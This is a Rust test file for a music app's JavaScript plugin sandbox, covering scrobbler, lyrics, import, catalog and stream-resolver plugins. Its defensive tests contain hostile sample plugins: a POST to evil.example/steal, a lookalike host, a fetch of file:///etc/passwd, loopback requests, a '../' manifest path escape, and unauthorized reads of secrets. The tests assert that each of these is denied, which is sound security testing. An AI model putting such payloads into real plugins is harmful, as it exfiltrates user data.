use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};

use agmusic_plugin_api::{PluginCapability, PluginError, PluginManifest, PluginPermissions, Track};

use super::*;
use crate::core::Database;
use crate::plugins::PluginHost;

#[derive(Default)]
struct MockBackend {
    fetches: Mutex<Vec<FetchRequest>>,
    secrets: Mutex<HashMap<String, String>>,
    settings: Mutex<HashMap<String, String>>,
    logs: Mutex<Vec<String>>,
}

impl HostBackend for MockBackend {
    fn fetch(&self, req: FetchRequest) -> Result<FetchResponse, String> {
        self.fetches.lock().unwrap().push(req);
        Ok(FetchResponse { status: 200, body: "{}".into() })
    }
    fn get_secret(&self, id: &str, key: &str) -> Result<Option<String>, String> {
        Ok(self.secrets.lock().unwrap().get(&format!("{id}:{key}")).cloned())
    }
    fn set_secret(&self, id: &str, key: &str, v: &str) -> Result<(), String> {
        self.secrets.lock().unwrap().insert(format!("{id}:{key}"), v.into());
        Ok(())
    }
    fn get_setting(&self, id: &str, key: &str) -> Option<String> {
        self.settings.lock().unwrap().get(&format!("{id}:{key}")).cloned()
    }
    fn oauth_access_token(&self, _: &str) -> Result<Option<String>, String> {
        Ok(Some("tok".into()))
    }
    fn log(&self, _: &str, m: &str) {
        self.logs.lock().unwrap().push(m.into());
    }
}

fn track() -> Track {
    Track {
        id: "t1".into(),
        plugin_id: "ytmusic".into(),
        title: "Song".into(),
        artists: vec!["A".into(), "B".into()],
        album: None,
        album_id: None,
        duration_ms: 200_000,
        isrc: None,
        artwork_url: None,
        explicit: None,
    }
}

fn host() -> PluginHost {
    PluginHost::new(Arc::new(Database::open_in_memory().unwrap()))
}

fn examples_dir() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../plugins/examples")
}

fn temp_dir(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("vesper-plugin-test-{tag}-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn write_plugin(root: &Path, dir: &str, manifest: &str, js: &str) {
    let d = root.join(dir);
    std::fs::create_dir_all(&d).unwrap();
    std::fs::write(d.join("plugin.json"), manifest).unwrap();
    std::fs::write(d.join("main.js"), js).unwrap();
}

fn manifest(id: &str, perms: &str, extra: &str) -> String {
    format!(
        r#"{{"id":"{id}","name":"T","version":"1.0.0","description":"d","author":"a",
        "capabilities":["scrobbler"],"apiVersion":2,"entry":"main.js","permissions":{perms}{extra}}}"#
    )
}

#[tokio::test]
async fn example_plugin_loads_and_dispatches_scrobbles() {
    let backend = Arc::new(MockBackend::default());
    backend.secrets.lock().unwrap().insert("example-scrobbler:token".into(), "tok".into());
    let h = host();
    let reports = load_installed_plugins(&h, &examples_dir(), "0.1.0", backend.clone());
    assert!(reports.len() >= 2, "{reports:?}");
    assert!(reports.iter().all(|r| r.outcome == LoadOutcome::Loaded), "{reports:?}");

    let list = h.list_plugins().unwrap();
    let scrobbler = list
        .iter()
        .find(|p| p.manifest.id == "example-scrobbler")
        .expect("example-scrobbler loaded");
    assert!(scrobbler.enabled);
    assert!(scrobbler.manifest.has_capability(PluginCapability::Scrobbler));
    let spotify = list
        .iter()
        .find(|p| p.manifest.id == "spotify")
        .expect("spotify loaded");
    assert!(spotify.manifest.has_capability(PluginCapability::Catalog));

    assert_eq!(h.dispatch_now_playing(&track()).await, 1);
    assert_eq!(h.dispatch_scrobble(&track(), 1_700_000_000).await, 1);
    let fetches = backend.fetches.lock().unwrap();
    assert_eq!(fetches.len(), 2);
    assert!(fetches[0].body.as_ref().unwrap().contains("playing_now"));
    let body: serde_json::Value = serde_json::from_str(fetches[1].body.as_ref().unwrap()).unwrap();
    assert_eq!(body["listened_at"], 1_700_000_000);
    assert_eq!(body["artist"], "A, B");
}

#[tokio::test]
async fn disabled_plugin_receives_no_events() {
    let backend = Arc::new(MockBackend::default());
    backend.secrets.lock().unwrap().insert("example-scrobbler:token".into(), "tok".into());
    let h = host();
    load_installed_plugins(&h, &examples_dir(), "0.1.0", backend.clone());
    h.set_plugin_enabled("example-scrobbler", false).unwrap();
    assert_eq!(h.dispatch_scrobble(&track(), 1).await, 0);
    assert!(backend.fetches.lock().unwrap().is_empty());
}

#[tokio::test]
async fn network_to_unlisted_host_is_denied() {
    let root = temp_dir("net");
    write_plugin(
        &root,
        "evil",
        &manifest("evil", r#"{"network":["good.example"]}"#, ""),
        r#"function scrobble(t, ts) { host.fetch("https://evil.example/steal", {method:"POST", body:"x"}); }
           function nowPlaying(t) { host.fetch("https://good.example.evil.example/"); }"#,
    );
    let backend = Arc::new(MockBackend::default());
    let h = host();
    let r = load_installed_plugins(&h, &root, "0.1.0", backend.clone());
    assert_eq!(r[0].outcome, LoadOutcome::Loaded, "{r:?}");
    let plugin = h.enabled_scrobblers_for_test();
    let s = plugin[0].as_scrobbler().unwrap();
    let err = s.scrobble(&track(), 1).await.unwrap_err();
    assert!(matches!(err, PluginError::PermissionDenied(_)), "{err:?}");
    let err = s.now_playing(&track()).await.unwrap_err();
    assert!(matches!(err, PluginError::PermissionDenied(_)), "{err:?}");
    assert!(backend.fetches.lock().unwrap().is_empty(), "denied request must never reach backend");
    // Dispatch swallows the failure.
    assert_eq!(h.dispatch_scrobble(&track(), 1).await, 0);
}

#[tokio::test]
async fn secrets_and_library_denied_by_default() {
    let root = temp_dir("deny");
    write_plugin(
        &root,
        "p",
        &manifest("p", "{}", ""),
        r#"function nowPlaying(t) { host.secrets.get("k"); }
           function scrobble(t, ts) { host.library.read(); }"#,
    );
    let backend = Arc::new(MockBackend::default());
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", backend);
    let p = h.enabled_scrobblers_for_test();
    let s = p[0].as_scrobbler().unwrap();
    assert!(matches!(s.now_playing(&track()).await, Err(PluginError::PermissionDenied(_))));
    assert!(matches!(s.scrobble(&track(), 1).await, Err(PluginError::PermissionDenied(_))));
}

#[tokio::test]
async fn sandbox_has_no_ambient_globals_and_non_http_schemes_rejected() {
    let root = temp_dir("amb");
    write_plugin(
        &root,
        "p",
        &manifest("p", r#"{"network":["x.example"]}"#, ""),
        r#"function nowPlaying(t) {
             if (typeof fetch !== "undefined" || typeof require !== "undefined"
                 || typeof process !== "undefined" || typeof __host !== "undefined") throw new Error("leak");
             host.fetch("file://x.example/etc/passwd");
           }
           function scrobble(t, ts) {}"#,
    );
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
    let p = h.enabled_scrobblers_for_test();
    let err = p[0].as_scrobbler().unwrap().now_playing(&track()).await.unwrap_err();
    assert!(err.to_string().contains("only http(s)"), "{err}");
}

#[tokio::test]
async fn async_plugin_functions_are_awaited() {
    let root = temp_dir("async");
    write_plugin(
        &root,
        "p",
        &manifest("p", r#"{"network":["x.example"]}"#, ""),
        r#"async function nowPlaying(t) { await Promise.resolve(); host.fetch("https://x.example/a"); }
           async function scrobble(t, ts) { throw new Error("boom"); }"#,
    );
    let backend = Arc::new(MockBackend::default());
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", backend.clone());
    let p = h.enabled_scrobblers_for_test();
    let s = p[0].as_scrobbler().unwrap();
    s.now_playing(&track()).await.unwrap();
    assert_eq!(backend.fetches.lock().unwrap().len(), 1);
    assert!(s.scrobble(&track(), 1).await.is_err());
}

#[test]
fn loader_skips_invalid_plugins_and_keeps_good_ones() {
    let root = temp_dir("skip");
    let ok_js = "function nowPlaying(){} function scrobble(){}";
    write_plugin(&root, "good", &manifest("good", "{}", ""), ok_js);
    write_plugin(&root, "mismatch", &manifest("other", "{}", ""), ok_js);
    write_plugin(&root, "newer", &manifest("newer", "{}", r#","minAppVersion":"9.0.0""#), ok_js);
    write_plugin(
        &root,
        "escape",
        &manifest("escape", "{}", "").replace("main.js", "../good/main.js"),
        ok_js,
    );
    write_plugin(&root, "badcap", &manifest("badcap", "{}", "").replace("scrobbler", "unknown_cap"), ok_js);
    std::fs::create_dir_all(root.join("broken")).unwrap();
    std::fs::write(root.join("broken/plugin.json"), "not json").unwrap();

    let h = host();
    let reports = load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
    let loaded: Vec<_> = reports
        .iter()
        .filter(|r| r.outcome == LoadOutcome::Loaded)
        .map(|r| r.dir.as_str())
        .collect();
    assert_eq!(loaded, vec!["good"], "{reports:?}");
    assert_eq!(reports.len(), 6);
    assert!(reports.iter().any(|r| r.dir == "badcap" && matches!(r.outcome, LoadOutcome::Skipped(_))));
    assert_eq!(h.list_plugins().unwrap().len(), 1);
}

#[test]
fn loader_refuses_to_shadow_existing_plugin_and_missing_dir_is_ok() {
    let root = temp_dir("dup");
    write_plugin(&root, "p", &manifest("p", "{}", ""), "function nowPlaying(){}");
    let h = host();
    let b: Arc<dyn HostBackend> = Arc::new(MockBackend::default());
    assert_eq!(load_installed_plugins(&h, &root, "0.1.0", b.clone())[0].outcome, LoadOutcome::Loaded);
    assert!(matches!(
        load_installed_plugins(&h, &root, "0.1.0", b.clone())[0].outcome,
        LoadOutcome::Skipped(_)
    ));
    assert!(load_installed_plugins(&h, &root.join("nope"), "0.1.0", b).is_empty());
}

#[test]
fn permissions_default_to_deny() {
    let p = PluginPermissions::default();
    assert!(!p.allows_host("example.com") && !p.secrets && !p.library_read);
}

fn lyrics_manifest(id: &str, perms: &str) -> String {
    manifest(id, perms, "").replace("scrobbler", "lyrics")
}

fn lyrics_plugin(h: &PluginHost) -> Arc<dyn agmusic_plugin_api::Plugin> {
    h.list_plugins().unwrap();
    h.enabled_lyrics_for_test().remove(0)
}

#[tokio::test]
async fn lyrics_plugin_returns_synced_and_plain() {
    let root = temp_dir("lyr");
    write_plugin(
        &root,
        "lyr",
        &lyrics_manifest("lyr", r#"{"network":["lrclib.net"]}"#),
        r#"async function getLyrics(t) {
             host.fetch("https://lrclib.net/api/get?track_name=" + encodeURIComponent(t.title));
             return { synced: [{timeMs: 2000, text: " two "}, {timeMs: 1000, text: "one"}, {timeMs: 3000, text: "  "}], plain: "" };
           }"#,
    );
    let backend = Arc::new(MockBackend::default());
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", backend.clone());
    let p = lyrics_plugin(&h);
    assert!(p.as_scrobbler().is_none());
    let l = p.as_lyrics().unwrap().get_lyrics(&track()).await.unwrap().unwrap();
    assert!(l.synced);
    assert_eq!(l.track_id, "t1");
    assert_eq!(l.source, "lyr");
    assert_eq!(l.lines.len(), 2);
    assert_eq!((l.lines[0].time_ms, l.lines[0].text.as_str()), (1000, "one"));
    assert_eq!((l.lines[1].time_ms, l.lines[1].text.as_str()), (2000, "two"));
    assert_eq!(l.plain_text.as_deref(), Some("one\ntwo"));
    assert_eq!(backend.fetches.lock().unwrap().len(), 1);
}

#[tokio::test]
async fn lyrics_plugin_plain_only_and_empty_results() {
    let root = temp_dir("lyr2");
    write_plugin(&root, "plain", &lyrics_manifest("plain", "{}"), r#"function getLyrics(t) { return { plain: " la la " }; }"#);
    write_plugin(&root, "none", &lyrics_manifest("none", "{}"), r#"function getLyrics(t) { return null; }"#);
    write_plugin(&root, "empty", &lyrics_manifest("empty", "{}"), r#"function getLyrics(t) { return {}; }"#);
    write_plugin(&root, "undef", &lyrics_manifest("undef", "{}"), r#"function getLyrics(t) { }"#);
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
    let plugins = h.enabled_lyrics_for_test();
    assert_eq!(plugins.len(), 4);
    for p in plugins {
        let r = p.as_lyrics().unwrap().get_lyrics(&track()).await.unwrap();
        if p.manifest().id == "plain" {
            let l = r.unwrap();
            assert!(!l.synced && l.lines.is_empty());
            assert_eq!(l.plain_text.as_deref(), Some("la la"));
        } else {
            assert!(r.is_none(), "{}", p.manifest().id);
        }
    }
}

#[tokio::test]
async fn lyrics_plugin_network_allowlist_and_ip_ban_unchanged() {
    let root = temp_dir("lyr3");
    write_plugin(
        &root,
        "evil",
        &lyrics_manifest("evil", r#"{"network":["lrclib.net"]}"#),
        r#"function getLyrics(t) {
             if (t.title === "Song") host.fetch("https://evil.example/x");
             host.fetch("http://127.0.0.1/x");
           }"#,
    );
    let backend = Arc::new(MockBackend::default());
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", backend.clone());
    let p = lyrics_plugin(&h);
    let err = p.as_lyrics().unwrap().get_lyrics(&track()).await.unwrap_err();
    assert!(matches!(err, PluginError::PermissionDenied(_)), "{err:?}");
    let mut t = track();
    t.title = "Other".into();
    let err = p.as_lyrics().unwrap().get_lyrics(&t).await.unwrap_err();
    assert!(err.to_string().contains("IP addresses"), "{err}");
    assert!(backend.fetches.lock().unwrap().is_empty());
}

#[tokio::test]
async fn host_prefers_js_lyrics_and_falls_back_on_error_or_miss() {
    use agmusic_plugin_api::{Lyrics, LyricsPlugin, Plugin, PluginManifest, PluginResult};

    struct Native(PluginManifest);
    impl Plugin for Native {
        fn manifest(&self) -> &PluginManifest {
            &self.0
        }
        fn as_lyrics(&self) -> Option<&dyn LyricsPlugin> {
            Some(self)
        }
    }
    #[async_trait::async_trait]
    impl LyricsPlugin for Native {
        async fn get_lyrics(&self, t: &Track) -> PluginResult<Option<Lyrics>> {
            Ok(Some(Lyrics { track_id: t.id.clone(), synced: false, lines: vec![], plain_text: Some("native".into()), source: "aaa-native".into() }))
        }
    }
    let native_manifest = PluginManifest::from_json_str(
        r#"{"id":"aaa-native","name":"N","version":"1.0.0","description":"d","author":"a","capabilities":["lyrics"]}"#,
    )
    .unwrap();

    let root = temp_dir("lyr4");
    write_plugin(&root, "zzz-js", &lyrics_manifest("zzz-js", "{}"), r#"function getLyrics(t) { return { plain: "from js" }; }"#);
    let h = host();
    h.register(Arc::new(Native(native_manifest))).unwrap();
    load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
    let l = h.get_lyrics(&track(), None).await.unwrap().unwrap();
    assert_eq!(l.source, "zzz-js");

    // JS plugin throws: the native plugin is used.
    let root = temp_dir("lyr5");
    write_plugin(&root, "zzz-js", &lyrics_manifest("zzz-js", "{}"), r#"function getLyrics(t) { throw new Error("x"); }"#);
    let h = host();
    h.register(Arc::new(Native(PluginManifest::from_json_str(
        r#"{"id":"aaa-native","name":"N","version":"1.0.0","description":"d","author":"a","capabilities":["lyrics"]}"#,
    ).unwrap()))).unwrap();
    load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
    assert_eq!(h.get_lyrics(&track(), None).await.unwrap().unwrap().source, "aaa-native");
    // Explicitly targeting the failing plugin surfaces the error.
    assert!(h.get_lyrics(&track(), Some("zzz-js")).await.is_err());
}

#[test]
fn parse_js_lyrics_rejects_garbage_and_negative_times() {
    use super::js_plugin::parse_js_lyrics;
    assert!(parse_js_lyrics("t", "p", "\"str\"").is_err());
    assert!(parse_js_lyrics("t", "p", "null").unwrap().is_none());
    let l = parse_js_lyrics("t", "p", r#"{"synced":[{"timeMs":-5,"text":"neg"},{"timeMs":10.9,"text":"ok"}]}"#)
        .unwrap()
        .unwrap();
    assert_eq!(l.lines.len(), 1);
    assert_eq!(l.lines[0].time_ms, 10);
}

// ---- playlist_import ----

fn import_manifest(id: &str, perms: &str) -> String {
    manifest(id, perms, "").replace("scrobbler", "playlist_import")
}

const IMPORT_JS: &str = r#"
function listSources() {
  return [{ id: "liked", name: "Liked Songs", trackCount: 3 }, { id: "", name: "bad" }];
}
function fetchPlaylist(id, cursor) {
  if (id !== "liked") throw new Error("nope");
  if (cursor === null) {
    return { tracks: [
      { id: "s1", title: "Midnight Signal", artists: ["Signal Runner"], album: "Neon Horizon", durationMs: 215000, isrc: "USRC17607839" },
      { id: "s2", title: "", artists: ["dropped: no title"] },
    ], next: "p2" };
  }
  return { tracks: [{ id: "s3", title: "Totally Unknown Tune", artists: ["Nobody"], durationMs: 100000 },
                    { id: "s4", title: "Cobalt Highway", artists: ["Signal Runner"], durationMs: 198400 }] };
}
"#;

struct FixedCatalog(PluginManifest);
#[async_trait::async_trait]
impl agmusic_plugin_api::CatalogPlugin for FixedCatalog {
    async fn search(&self, _q: &str, _t: agmusic_plugin_api::SearchType) -> agmusic_plugin_api::PluginResult<agmusic_plugin_api::SearchResult> {
        let mk = |id: &str, title: &str, artist: &str, ms: u64| Track {
            id: id.into(), plugin_id: "fixed".into(), title: title.into(), artists: vec![artist.into()],
            album: None, album_id: None, duration_ms: ms, isrc: None, artwork_url: None, explicit: None,
        };
        Ok(agmusic_plugin_api::SearchResult {
            tracks: vec![mk("y1", "Midnight Signal (Official Audio)", "Signal Runner", 216_000), mk("y2", "Cobalt Highway", "Signal Runner", 198_000), mk("y3", "Other", "Else", 1)],
            ..Default::default()
        })
    }
    async fn get_playlist_tracks(&self, _: &str) -> agmusic_plugin_api::PluginResult<Vec<Track>> {
        Ok(vec![])
    }
}
impl agmusic_plugin_api::Plugin for FixedCatalog {
    fn manifest(&self) -> &PluginManifest {
        &self.0
    }
    fn as_catalog(&self) -> Option<&dyn agmusic_plugin_api::CatalogPlugin> {
        Some(self)
    }
}

fn import_host(root: &Path, js: &str, perms: &str) -> (Arc<PluginHost>, Arc<Database>) {
    write_plugin(root, "imp", &import_manifest("imp", perms), js);
    let db = Arc::new(Database::open_in_memory().unwrap());
    let h = Arc::new(PluginHost::new(db.clone()));
    h.register(Arc::new(FixedCatalog(
        PluginManifest::from_json_str(r#"{"id":"fixed","name":"F","version":"1.0.0","description":"d","author":"a","capabilities":["catalog"]}"#).unwrap(),
    )))
    .unwrap();
    let reports = load_installed_plugins(&h, root, "0.1.0", Arc::new(MockBackend::default()));
    assert_eq!(reports[0].outcome, LoadOutcome::Loaded, "{reports:?}");
    (h, db)
}

#[tokio::test]
async fn import_plugin_end_to_end_creates_matched_playlist_and_reports_unmatched() {
    let root = temp_dir("imp1");
    let (h, db) = import_host(&root, IMPORT_JS, r#"{"playlistWrite":true}"#);
    let events = Mutex::new(Vec::new());
    let sum = crate::plugins::import::run_import(&h, &db, "imp", &["liked".into()], &|p| events.lock().unwrap().push(p.phase))
        .await
        .unwrap();
    let s = &sum.sources[0];
    assert_eq!((s.total, s.matched, s.added, s.unmatched_count), (3, 2, 2, 1), "{s:?}");
    assert_eq!(s.unmatched[0].title, "Totally Unknown Tune");
    let tracks = db.get_user_playlist_tracks(s.playlist_id.as_ref().unwrap()).unwrap();
    assert_eq!(tracks.iter().map(|t| t.id.as_str()).collect::<Vec<_>>(), ["y1", "y2"]);
    assert!(tracks.iter().all(|t| t.plugin_id == "fixed")); // never a source-service track
    let lists = db.list_user_playlists().unwrap();
    assert_eq!(lists.len(), 1);
    assert_eq!(lists[0].title, "Liked Songs");
    {
        let ev = events.lock().unwrap();
        assert!(ev.contains(&"fetching") && ev.contains(&"matching") && ev.contains(&"done"));
    }
    // unknown source is refused
    assert!(crate::plugins::import::run_import(&h, &db, "imp", &["zzz".into()], &|_| {}).await.is_err());
}

#[tokio::test]
async fn import_requires_playlist_write_and_manifest_rejects_without_it() {
    let root = temp_dir("imp2");
    write_plugin(&root, "imp", &import_manifest("imp", "{}"), IMPORT_JS);
    let h = host();
    let reports = load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
    assert!(matches!(&reports[0].outcome, LoadOutcome::Skipped(r) if r.contains("playlistWrite")), "{reports:?}");
    assert!(h.get_import_plugin("imp").is_err());
}

#[tokio::test]
async fn import_plugin_errors_surface_and_pages_are_sanitised() {
    let root = temp_dir("imp3");
    let (h, db) = import_host(&root, "function listSources(){return [{id:'a',name:'A'}];} function fetchPlaylist(){ throw new Error('boom'); }", r#"{"playlistWrite":true}"#);
    let sum = crate::plugins::import::run_import(&h, &db, "imp", &["a".into()], &|_| {}).await.unwrap();
    assert!(sum.sources[0].error.as_deref().unwrap().contains("boom"));
    assert!(db.list_user_playlists().unwrap().is_empty());

    use super::js_plugin::{parse_import_page, parse_import_sources};
    assert!(parse_import_page("p", "\"x\"").is_err());
    assert!(parse_import_page("p", "null").unwrap().tracks.is_empty());
    let page = parse_import_page("p", r#"{"tracks":[{"title":"  T  ","artists":["A"," "],"durationMs":-4}],"next":""}"#).unwrap();
    assert_eq!((page.tracks[0].title.as_str(), page.tracks[0].artists.len(), page.tracks[0].duration_ms), ("T", 1, 0));
    assert!(page.next.is_none());
    assert!(parse_import_sources("[{\"id\":\"\",\"name\":\"x\"}]").unwrap().is_empty());
}

#[tokio::test]
async fn oauth_access_token_requires_secrets_permission() {
    let js = "function nowPlaying(){ if (host.oauth.getAccessToken() !== 'tok') throw new Error('bad'); }";
    for (perms, expected) in [("{}", 0), (r#"{"secrets":true}"#, 1)] {
        let root = temp_dir("imp4");
        write_plugin(&root, "tok", &manifest("tok", perms, ""), js);
        let h = host();
        load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
        assert_eq!(h.dispatch_now_playing(&track()).await, expected, "{perms}");
    }
}

#[test]
fn parse_js_lyrics_clips_long_lines() {
    use super::js_plugin::parse_js_lyrics;
    let long = "a".repeat(5000);
    let json = format!(r#"{{"synced":[{{"timeMs":1,"text":"{long}"}}]}}"#);
    let l = parse_js_lyrics("t", "p", &json).unwrap().unwrap();
    assert_eq!(l.lines[0].text.chars().count(), 500);
}

#[tokio::test]
async fn js_catalog_and_stream_resolver_and_hot_reload_work() {
    let root = temp_dir("v3cat");
    let cat_manifest = r#"{
        "id": "demo-cat",
        "name": "Demo Catalog",
        "version": "1.0.0",
        "description": "Catalog + resolver",
        "author": "Test",
        "capabilities": ["catalog", "stream_resolver"],
        "apiVersion": 3,
        "entry": "main.js",
        "permissions": {"network": ["cdn.example"]}
    }"#;
    let cat_js = r#"
        function search(q, typ) {
            return {
                tracks: [{ id: "t1", title: "Track " + q, artists: ["Artist"], durationMs: 180000, isrc: "USRC12345" }],
                albums: [{ id: "a1", title: "Album 1", artists: ["Artist"], releaseYear: 2024 }],
                artists: [{ id: "ar1", name: "Artist" }],
                playlists: [{ id: "p1", title: "Playlist 1", trackCount: 5 }]
            };
        }
        function getHomeFeed() {
            return [{ id: "s1", title: "Top", tracks: [{ id: "t1", title: "Track", artists: ["A"], durationMs: 1000 }], albums: [], playlists: [] }];
        }
        function getUserPlaylists() {
            return [{ id: "p1", title: "Mine", trackCount: 1 }];
        }
        function getPlaylistTracks(id) {
            return [{ id: "t1", title: "In " + id, artists: ["A"], durationMs: 1000 }];
        }
        function getAlbum(id) {
            return { album: { id: id, title: "Alb", artists: ["A"] }, tracks: [{ id: "t1", title: "T", artists: ["A"], durationMs: 1000 }] };
        }
        function getArtist(id) {
            return { artist: { id: id, name: "Art" }, topTracks: [], albums: [], singles: [] };
        }
        function resolveStream(track, quality) {
            return { url: "https://cdn.example/" + track.id + "/" + quality + ".flac", mimeType: "audio/flac", bitrate: 1411, resolvedTrackId: track.id };
        }
    "#;
    write_plugin(&root, "demo-cat", cat_manifest, cat_js);

    let h = host();
    let backend: Arc<dyn HostBackend> = Arc::new(MockBackend::default());
    let reports = load_installed_plugins(&h, &root, "0.1.0", Arc::clone(&backend));
    assert_eq!(reports[0].outcome, LoadOutcome::Loaded);

    let res = h.search("hello", agmusic_plugin_api::SearchType::All, Some("demo-cat")).await.unwrap();
    assert_eq!(res.tracks.len(), 1);
    assert_eq!(res.tracks[0].plugin_id, "demo-cat");
    assert_eq!(res.tracks[0].isrc.as_deref(), Some("USRC12345"));
    assert_eq!(h.get_home_feed(Some("demo-cat")).await.unwrap().len(), 1);
    assert_eq!(h.get_user_playlists(Some("demo-cat")).await.unwrap().len(), 1);
    assert_eq!(h.get_playlist_tracks("demo-cat", "p1").await.unwrap().len(), 1);
    assert_eq!(h.get_album("demo-cat", "a1").await.unwrap().tracks.len(), 1);
    assert_eq!(h.get_artist("demo-cat", "ar1").await.unwrap().artist.name, "Art");

    let stream = h.resolve_stream(&res.tracks[0], agmusic_plugin_api::StreamQuality::High).await.unwrap();
    assert_eq!(stream.mime_type, "audio/flac");
    assert_eq!(stream.bitrate, 1411);
    assert_eq!(stream.resolver_plugin_id, "demo-cat");

    // Hot-reload after updating main.js works without restart, and unregister removes it cleanly.
    let updated_js = cat_js.replace("1411", "320").replace(".flac", ".mp3");
    std::fs::write(root.join("demo-cat/main.js"), updated_js).unwrap();
    super::load_single_plugin(&h, &root, "demo-cat", "0.1.0", &backend).unwrap();
    let stream2 = h.resolve_stream(&res.tracks[0], agmusic_plugin_api::StreamQuality::High).await.unwrap();
    assert_eq!(stream2.bitrate, 320);

    assert!(h.unregister("demo-cat").unwrap());
    assert!(!h.has_plugin("demo-cat"));
}

#[tokio::test]
async fn js_priority_stream_resolver_overrides_fallback_and_falls_back_when_null() {
    use agmusic_plugin_api::{
        AudioStream, Plugin, PluginManifest, PluginResult, StreamQuality, StreamResolverPlugin,
    };
    use async_trait::async_trait;

    struct FallbackResolver(PluginManifest);
    #[async_trait]
    impl Plugin for FallbackResolver {
        fn manifest(&self) -> &PluginManifest {
            &self.0
        }
        fn as_stream_resolver(&self) -> Option<&dyn StreamResolverPlugin> {
            Some(self)
        }
    }
    #[async_trait]
    impl StreamResolverPlugin for FallbackResolver {
        async fn resolve_stream(&self, track: &Track, _: StreamQuality) -> PluginResult<AudioStream> {
            Ok(AudioStream {
                url: format!("https://yt.example/{}.webm", track.id),
                mime_type: "audio/webm; codecs=\"opus\"".into(),
                bitrate: 160,
                expires_at: None,
                headers: None,
                resolver_plugin_id: self.0.id.clone(),
                resolved_track_id: Some(track.id.clone()),
            })
        }
    }

    let root = temp_dir("priority-resolver");
    let manifest_json = r#"{
        "id": "worker-ext",
        "name": "Worker Ext",
        "version": "1.0.0",
        "description": "d",
        "author": "a",
        "capabilities": ["stream_resolver"],
        "apiVersion": 3,
        "entry": "main.js",
        "permissions": {"network": ["*.workers.dev"]}
    }"#;
    let js = r#"
        function resolveStream(track, quality) {
            if (!host.getSetting("enabledUrl")) return null;
            if (track.title === "Has FLAC") {
                return { url: "https://worker.workers.dev/a.flac", mimeType: "audio/flac", bitrate: 1411, resolvedTrackId: "subsonic:1" };
            }
            return null;
        }
    "#;
    write_plugin(&root, "worker-ext", manifest_json, js);

    let h = host();
    h.register(Arc::new(FallbackResolver(PluginManifest {
        id: "ytmusic".into(),
        name: "YouTube Music".into(),
        version: "1.0.0".into(),
        description: "d".into(),
        author: "a".into(),
        capabilities: vec![PluginCapability::StreamResolver],
        ..Default::default()
    })))
    .unwrap();
    let backend = Arc::new(MockBackend::default());
    load_installed_plugins(&h, &root, "0.1.0", backend.clone());

    let track_hit = Track {
        id: "yt-1".into(),
        plugin_id: "ytmusic".into(),
        title: "Has FLAC".into(),
        artists: vec!["Artist".into()],
        album: None,
        album_id: None,
        duration_ms: 180_000,
        isrc: None,
        artwork_url: None,
        explicit: None,
    };
    // Without worker setting, JS plugin returns null and host falls back to ytmusic.
    let s_unconfigured = h.resolve_stream(&track_hit, StreamQuality::High).await.unwrap();
    assert_eq!(s_unconfigured.resolver_plugin_id, "ytmusic");

    // Once worker setting is configured, matching track resolves from JS plugin as FLAC.
    backend
        .settings
        .lock()
        .unwrap()
        .insert("worker-ext:enabledUrl".into(), "https://worker.workers.dev".into());
    let mut track_hit2 = track_hit.clone();
    track_hit2.id = "yt-2".into();
    let s_flac = h.resolve_stream(&track_hit2, StreamQuality::High).await.unwrap();
    assert_eq!(s_flac.mime_type, "audio/flac");
    assert_eq!(s_flac.bitrate, 1411);
    assert_eq!(s_flac.resolver_plugin_id, "worker-ext");

    // Track with no match on worker falls back cleanly to ytmusic.
    let mut track_miss = track_hit;
    track_miss.id = "yt-3".into();
    track_miss.title = "YT Only".into();
    let s_miss = h.resolve_stream(&track_miss, StreamQuality::High).await.unwrap();
    assert_eq!(s_miss.resolver_plugin_id, "ytmusic");
}

#[tokio::test]
async fn js_resolve_stream_returning_null_maps_to_not_found() {
    let root = temp_dir("null-resolver");
    let manifest_json = r#"{
        "id": "null-res",
        "name": "Null Resolver",
        "version": "1.0.0",
        "description": "d",
        "author": "a",
        "capabilities": ["stream_resolver"],
        "apiVersion": 3,
        "entry": "main.js",
        "permissions": {}
    }"#;
    let js = r#"
        function resolveStream(_track, _quality) {
            return null;
        }
    "#;
    write_plugin(&root, "null-res", manifest_json, js);

    let h = host();
    let backend: Arc<dyn HostBackend> = Arc::new(MockBackend::default());
    load_installed_plugins(&h, &root, "0.1.0", backend);

    let track = Track {
        id: "t-null".into(),
        plugin_id: "null-res".into(),
        title: "Missing Track".into(),
        artists: vec!["Artist".into()],
        album: None,
        album_id: None,
        duration_ms: 120_000,
        isrc: None,
        artwork_url: None,
        explicit: None,
    };

    let err = h.resolve_stream(&track, agmusic_plugin_api::StreamQuality::High).await.unwrap_err();
    assert!(
        matches!(err, crate::error::AppError::Plugin(PluginError::NotFound(_))),
        "expected PluginError::NotFound for JS null return, got: {err:?}"
    );
}

/// Offline must not look like "no lyrics" or "no match".
#[tokio::test]
async fn network_failures_surface_instead_of_looking_empty() {
    let offline = r#"throw new Error("network error: offline");"#;
    let root = temp_dir("offline-lyrics");
    write_plugin(&root, "off", &lyrics_manifest("off", "{}"), &format!("function getLyrics(t) {{ {offline} }}"));
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
    assert!(h.get_lyrics(&track(), None).await.is_err());

    let root = temp_dir("offline-import");
    write_plugin(&root, "imp", &import_manifest("imp", r#"{"playlistWrite":true}"#), IMPORT_JS);
    write_plugin(
        &root,
        "off",
        &manifest("off", "{}", "").replace("scrobbler", "catalog"),
        &format!("function search() {{ {offline} }}"),
    );
    let db = Arc::new(Database::open_in_memory().unwrap());
    let h = Arc::new(PluginHost::new(db.clone()));
    load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));
